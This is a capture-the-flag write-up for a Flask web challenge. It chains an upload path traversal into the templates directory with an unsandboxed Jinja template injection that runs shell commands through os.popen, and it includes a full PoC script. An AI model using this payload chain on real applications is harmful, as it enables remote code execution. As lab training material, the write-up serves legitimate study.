![cover](images/ntikuma/cover.jpg)

## Overview

<strong>Difficulty:</strong> Easy | <strong>OS:</strong> Linux (web challenge) | <strong>Points:</strong> 15

Ntikuma Codes is a jobs site with a CV upload. The app is Flask on Werkzeug 3.1.9, Python 3.11. It has two routes: GET / takes a section parameter, and POST /upload takes the CV. The upload handler strips leading dots and slashes from the filename but leaves interior path components alone. The render endpoint serves templates/SECTION.html through unsandboxed Jinja. Put a file we control into the templates directory, then make the app render it.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.104.74
PORT     STATE SERVICE
13948/tcp open  unknown
```

One port. The page is a jobs site, served by Flask/Werkzeug 3.1.9 on Python 3.11. The app has two routes. GET / uses a section parameter, and POST /upload uses a form field named cv.

The section parameter is whitelisted to `home`, `services`, `about` and `careers`. Anything else returns a 404 with a reflected message.

```bash
$ curl -s "http://10.10.104.74:13948/?section=admin"
SECTION_NOT_FOUND ... restricted or does not exist
```

That is a dead end on its own. The upload is more interesting. It checks the declared Content-Type against an allowlist and nothing else. No extension check. No magic byte check. The response is also a directory existence oracle. A success flash means the target subdirectory exists. A danger flash means it does not.

## Mapping the upload tree

The instance was flaky during the run. Probes sometimes returned a danger flash or timed out for no reason. We retried every probe up to four times before trusting a verdict. With that rule, the oracle walks the filesystem layout from the uploads directory. We learn that the app lives at /app, uploads land in /app/uploads, and a real subdirectory called images exists there.

The filename handling only strips leading dots and slashes. Interior components survive. A name can enter images and then climb back out:

```bash
images/../../templates/pwn.html
```

On disk that resolves like this:

```bash
/app/uploads/images/../../templates/pwn.html
  -> /app/templates/pwn.html
```

We are writing into the app's template directory. The upload directory itself is never served. The render endpoint is the only way out, and it reads from templates.

## Foothold: plant a template

The MIME allowlist only looks at the declared type. The body can be anything. We create `pwn.html` with a Jinja payload and declare it as a PDF.

```bash
printf '{{ cycler.__init__.__globals__.os.popen("cat /flag.txt").read() }}' > pwn.html
curl -s -F 'cv=@pwn.html;type=application/pdf' \
     -F 'filename=images/../../templates/pwn.html' \
     http://10.10.104.74:13948/upload
Application submitted successfully!
```

The success flash confirms the write. Now /app/templates/pwn.html is a template we control.

## Exploitation: unsandboxed Jinja

The section endpoint builds templates/SECTION.html and renders it with Jinja. It does not use a sandbox. Our payload uses the `cycler` global, which Jinja makes available. Its `__init__.__globals__` reaches the `os` module directly, so we skip the longer `__subclasses__` walk. The payload is short:

```bash
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

We request the section by name.

```bash
$ curl -s "http://10.10.104.74:13948/?section=pwn"
nestcon{ntikumacodes_9b45a128d7b2}
```

The template ran on the server and the command output came back in the page. That is the flag.

## Full PoC

```bash
#!/bin/bash
TARGET="${1:?usage: ./poc.sh <host:port>}"
printf '{{ cycler.__init__.__globals__.os.popen("cat /flag.txt").read() }}' > pwn.html
curl -s -F 'cv=@pwn.html;type=application/pdf' \
     -F 'filename=images/../../templates/pwn.html' \
     "http://$TARGET/upload"
curl -s "http://$TARGET/?section=pwn"
```

<strong>Download:</strong> [poc.sh](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ntikuma/poc.sh)

Two details matter. The traversal has to route through the real images subdirectory. The handler strips leading dots and slashes, so a plain ../../templates path is rewritten before the write. And the retry rule is real. The spawn was unreliable enough that a single danger flash means nothing.

## Attack chain

```bash
nmap --> 13948/tcp Flask/Werkzeug 3.1.9
  |
  v
GET /?section= --> whitelist only, everything else 404
POST /upload --> MIME allowlist, no extension or magic check
  |
  v
upload response --> directory existence oracle --> images/ exists
  |
  v
filename images/../../templates/pwn.html --> /app/templates/pwn.html
  |
  v
GET /?section=pwn --> unsandboxed Jinja --> cycler --> os.popen
  |
  v
cat /flag.txt --> nestcon{ntikumacodes_9b45a128d7b2}
```
